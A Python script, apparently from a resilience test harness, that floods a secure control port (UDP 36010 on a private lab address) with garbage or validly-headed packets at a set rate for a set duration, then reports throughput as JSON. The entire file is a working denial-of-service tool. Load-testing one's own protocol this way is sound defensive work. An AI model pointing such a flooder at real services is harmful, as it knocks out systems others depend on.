"""Rate-bounded UDP flood against the secure control port (:36010).

Off-path attacker container. Two payload classes:
  garbage: random bytes with bad magic (cheap reject path)
  magic:   valid R2C1 header, random body (GCM reject path)

Time-boxed by --duration; the runner bounds the ladder (1k/10k/50k pps).
"""
from __future__ import annotations

import argparse
import json
import os
import socket
import time

import ravenlink


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="10.213.0.20")
    ap.add_argument("--port", type=int, default=36010)
    ap.add_argument("--pps", type=float, default=1000.0)
    ap.add_argument("--duration", type=float, default=30.0)
    ap.add_argument("--payload", choices=["garbage", "magic"], default="garbage")
    args = ap.parse_args()

    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    body = os.urandom(152)
    payload = body if args.payload == "garbage" else ravenlink.HEADER.pack(ravenlink.MAGIC, 1, 0, 1) + body
    period = 1.0 / args.pps
    t0 = time.monotonic()
    sent = 0
    try:
        while True:
            now = time.monotonic()
            if now - t0 >= args.duration:
                break
            due = t0 + sent * period
            if due > now:
                time.sleep(min(due - now, 0.005))
            s.sendto(payload, (args.target, args.port))
            sent += 1
    finally:
        s.close()
    elapsed = time.monotonic() - t0
    print(json.dumps({
        "attack": "dos_flood",
        "target": f"{args.target}:{args.port}",
        "requested_pps": args.pps,
        "payload_class": args.payload,
        "sent": sent,
        "elapsed_s": round(elapsed, 3),
        "achieved_pps": round(sent / elapsed, 1),
        "start_wall": time.time() - elapsed,
    }), flush=True)


if __name__ == "__main__":
    main()
